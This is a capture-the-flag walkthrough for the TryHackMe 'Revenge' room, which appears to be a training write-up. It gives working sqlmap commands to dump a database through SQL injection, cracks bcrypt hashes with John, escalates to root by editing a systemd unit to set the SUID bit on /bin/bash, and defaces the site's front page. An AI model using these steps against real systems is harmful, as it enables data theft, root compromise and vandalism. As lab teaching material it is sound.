# Revenge

![54 Revenge](../assets/revenge.jpg)

- **Room:** https://tryhackme.com/room/revenge
- **Difficulty:** Medium (both walkthroughs agree; the room page's text fetch does not expose the difficulty badge)
- **Duration:** Not stated on the room page
- **Type:** Boot2root CTF — break into the Rubber Ducky Inc. web server and deface its front page
- **Creator:** Nameless0ne (credited in both walkthroughs; not stated on the room page fetch)
- **Official description:** "You've been hired by Billy Joel to get revenge on Ducky Inc...the company that fired him. Can you break into the server and complete your mission?"

## Learning objectives

- Enumerate a web server with nmap and directory brute-forcing
- Identify and exploit SQL injection with sqlmap
- Dump database tables and crack bcrypt password hashes with John the Ripper
- Abuse sudo `systemctl` / `sudoedit` privileges to escalate to root
- Complete the actual objective — a web defacement — to trigger the final flag

## Tools used

- `nmap` (`-sC -sV`, or `-p- -A`) for port and service enumeration
- `gobuster` (or `dirsearch`) for directory discovery
- `sqlmap` for exploiting the SQL injection in `/products/<id>`
- `john` (John the Ripper) with `rockyou.txt` for cracking the dumped bcrypt hashes
- `ssh` for logging in with the cracked credentials
- `sudo`, `sudoedit`, `systemctl` for privilege escalation, plus `nano` to edit the service file and deface the homepage

## Diagrams

### The attack path — SQLi to root to defacement

```mermaid
flowchart TD
    A[Read Billy Joel's mission:\nbreak in and deface\nRubber Ducky Inc.] --> B[nmap: only 22 SSH\nand 80 nginx open]
    B --> C[gobuster: /index, /contact,\n/products, /login, /admin, /static]
    C --> D["/products/1 errors\nSQL injection confirmed"]
    D --> E["sqlmap --dbs\n→ database duckyinc"]
    E --> F["sqlmap dump duckyinc.user\n→ flag1"]
    F --> G["sqlmap dump duckyinc.system_user\n→ 3 users, bcrypt hashes"]
    G --> H["john --wordlist=rockyou.txt\n→ 1 password cracked"]
    H --> I["SSH in\ncat ~/flag2.txt → flag2"]
    I --> J["sudo -l: systemctl +\nsudoedit duckyinc.service"]
    J --> K["sudoedit duckyinc.service\nExecStart gives /bin/bash\nthe SUID bit"]
    K --> L["daemon-reload + restart\n/bin/bash -p → root"]
    L --> M["Deface index.html\n/root/flag3.txt appears"]
    M --> N["cat /root/flag3.txt\n→ flag3"]
```

*Diagram: every step feeds the next — the database dump hands over the SSH login, and the sudo service rule hands over root. Diagram created for this writeup.*

### Why sudoedit on a service file is root

```mermaid
flowchart LR
    A[sudoedit\n/etc/systemd/system/\nduckyinc.service] --> B{Who runs the\nservice?}
    B -->|systemd runs services\nas root| C[Attacker-controlled\nExecStart runs as root]
    C --> D[ExecStart sets the\nSUID bit on /bin/bash\n— or creates a root user]
    D --> E["/bin/bash -p\n= root shell"]
    B -->|If the unit were\nowned by a low-priv\nuser instead| F[No escalation\nedit buys nothing]
```

*Diagram: a service unit is a root-executed script — whoever can edit it can run anything as root. Diagram created for this writeup.*

## Methodology

The story: Billy Joel was fired from Rubber Ducky Inc. and hired you to get revenge — break into the server running the company website and deface the front page. Do not bring the site down. The sister room **Blog** tells the first half of the story, but it is not required.

### 1. Introduction — read the mission and start the machines

Download Billy's message from the room page and read it, then start the target machine and the AttackBox. Add the target to your hosts file so the site resolves by name:

```bash
echo "<MACHINE_IP> revenge.thm" | sudo tee -a /etc/hosts
```

**Answer — "Read through your mission and continue": No answer needed — checkbox.**

### 2. Reconnaissance — two ports, one website

A full scan finds only SSH and HTTP open:

```bash
nmap -sC -sV <MACHINE_IP>
```

```text
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-title: Home | Rubber Ducky Inc.
```

Directory brute-forcing finds the site structure. The `/admin` login page exists but is inoperable; the interesting page is `/products`:

```bash
gobuster dir -u http://<MACHINE_IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```text
/index               (Status: 200)
/contact             (Status: 200)
/products            (Status: 200)
/login               (Status: 200)
/admin               (Status: 200)
/static              (Status: 301)
```

### 3. Exploitation — SQL injection in the product page

Visiting `http://revenge.thm/products/1` returns a database error — the `id` parameter is injectable. Hand it to sqlmap and dump the databases:

```bash
sqlmap -u "http://revenge.thm/products/1" --batch --dbs
```

The only application database is `duckyinc`. List its tables, then dump the `user` table — the first flag is sitting in one of its rows:

```bash
sqlmap -u "http://revenge.thm/products/1" --batch -D duckyinc --tables
sqlmap -u "http://revenge.thm/products/1" --batch -D duckyinc -T user --dump
```

The `user` table has 10 entries (columns `id`, `email`, `company`, `username`, `_password`, `credit_card`); the flag is stored as a value in one of the rows.

**Answer — "flag1": Verify in lab — run the `user`-table dump above and read the flag value from the dumped rows.**

### 4. Privilege escalation (user) — crack the hashes, SSH in

Dump the second table, `system_user` — three system accounts with bcrypt password hashes:

```bash
sqlmap -u "http://revenge.thm/products/1" --batch -D duckyinc -T system_user --dump
```

```text
Database: duckyinc
Table: system_user
[3 entries]
| id | email               | username     | _password      |
| 1  | sadmin@duckyinc.org | server-admin | <bcrypt hash>  |
| 2  | kmotley@duckyinc.org| kmotley      | <bcrypt hash>  |
| 3  | dhughes@duckyinc.org| dhughes      | <bcrypt hash>  |
```

Save the hashes to a file and crack them with John the Ripper and rockyou — one password falls in about a minute and a half:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes
john --show hashes
```

Log in over SSH with the cracked credentials. The second flag is in the user's home directory:

```bash
ssh <cracked-user>@revenge.thm
ls
cat flag2.txt
```

**Answer — "flag2": Verify in lab — `cat ~/flag2.txt` after logging in over SSH with the cracked credentials.**

Check what the user can run as root:

```bash
sudo -l
```

```text
User <user> may run the following commands on duckyinc:
    (root) /bin/systemctl start duckyinc.service, /bin/systemctl enable duckyinc.service,
    /bin/systemctl restart duckyinc.service, /bin/systemctl daemon-reload,
    sudoedit /etc/systemd/system/duckyinc.service
```

### 5. Privilege escalation (root) — abuse the service file

The user can edit `duckyinc.service` as root. Open it with `sudoedit` and rewrite it so that, when the service runs as root, it gives `/bin/bash` the SUID bit:

```bash
sudoedit /etc/systemd/system/duckyinc.service
```

```ini
[Unit]
Description=Ducky Inc. web service

[Service]
Type=oneshot
ExecStart=/bin/chmod +s /bin/bash

[Install]
WantedBy=multi-user.target
```

(An equivalent alternative used in another walkthrough is an `ExecStart` that creates a new root user, e.g. `useradd -m -s /bin/bash m3` plus setting its password and adding it to sudo — either way, the service runs the command as root.)

Reload systemd, restart the service, and the SUID bit lands on `/bin/bash`:

```bash
sudo systemctl daemon-reload
sudo systemctl restart duckyinc.service
ls -l /bin/bash
/bin/bash -p
# id → uid=0(root)
```

You are root — but `/root/flag3.txt` does not exist yet. Root alone does not finish the room.

### 6. The defacement — the final flag only appears after the job is done

A clue sits in root's home: `/root/.viminfo` shows the administrator has been editing the website's `index.html`. That is the job Billy actually paid for — deface the front page:

```bash
nano /var/www/duckyinc/templates/index.html
```

Add a visible defacement message (e.g. "Hacked by..."). Now list `/root` again — `flag3.txt` (26 bytes) has appeared:

```bash
ls -lah /root
cat /root/flag3.txt
```

**Answer — "flag3": Verify in lab — `cat /root/flag3.txt` after editing `/var/www/duckyinc/templates/index.html`; the file does not exist until the defacement is done.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Read through your mission and continue | No answer needed — checkbox |
| 2 | flag1 | Verify in lab — dump the `duckyinc.user` table with sqlmap (`sqlmap -u "http://revenge.thm/products/1" --batch -D duckyinc -T user --dump`) and read the flag value from the dumped rows |
| 2 | flag2 | Verify in lab — log in over SSH with the John-cracked credentials, then `cat ~/flag2.txt` in the user's home directory |
| 2 | flag3 | Verify in lab — after defacing `/var/www/duckyinc/templates/index.html` as root, `cat /root/flag3.txt` (the file only appears once the front page is defaced) |

Note: 4 entries (2 tasks) — 1 checkbox plus 3 lab-only flags. Every question above is taken verbatim from the official room page (fetched 8 Dec 2026). **All three flag values are lab-only and are deliberately NOT printed here:** both independent public walkthroughs redact them (blurred screenshots), so no flag value could be verified from any public page — do not trust any flag value found elsewhere for this room; re-run the lab and read each flag with the method in the table. The cracked SSH username and password are redacted in both walkthroughs too; recover them yourself with `john --wordlist=/usr/share/wordlists/rockyou.txt hashes` followed by `john --show hashes`. The `system_user` usernames (`server-admin`, `kmotley`, `dhughes`) and the `user`-table usernames are visible in the walkthrough screenshots and are reproduced in the methodology. Difficulty "Medium" is from both walkthroughs; no duration is stated anywhere found, so none is printed. This is the classic boot2root **Revenge** (slug `revenge`, creator Nameless0ne) — not "Fools Mate, Revenge", the 2026 chess prototype-pollution sequel, which is a different room.

## Key takeaways

- **Parameterise your queries** — the `/products/<id>` endpoint built its SQL by string concatenation, so sqlmap walked out with the entire `duckyinc` database.
- **A dump is only the start** — the `user` table held flag1, but the `system_user` table held the bcrypt hashes that became the SSH login.
- **One weak password is enough** — John cracked one of the three hashes against rockyou in ~90 seconds, and that single credential opened SSH.
- **sudoedit on a service file is root** — systemd runs units as root, so anyone who can edit `duckyinc.service` can run arbitrary commands as root; audit `sudo -l` for `systemctl`/`sudoedit` pairs.
- **Root is not the finish line here** — `flag3.txt` only materialises after the actual objective (defacing `index.html`) is done, so read the mission, not just the privilege-escalation checklist.
- **Check `.viminfo` and shell history** — root's `.viminfo` pointed straight at the file the admin had been editing, which was the final step.

## Sources

- Official room: https://tryhackme.com/room/revenge
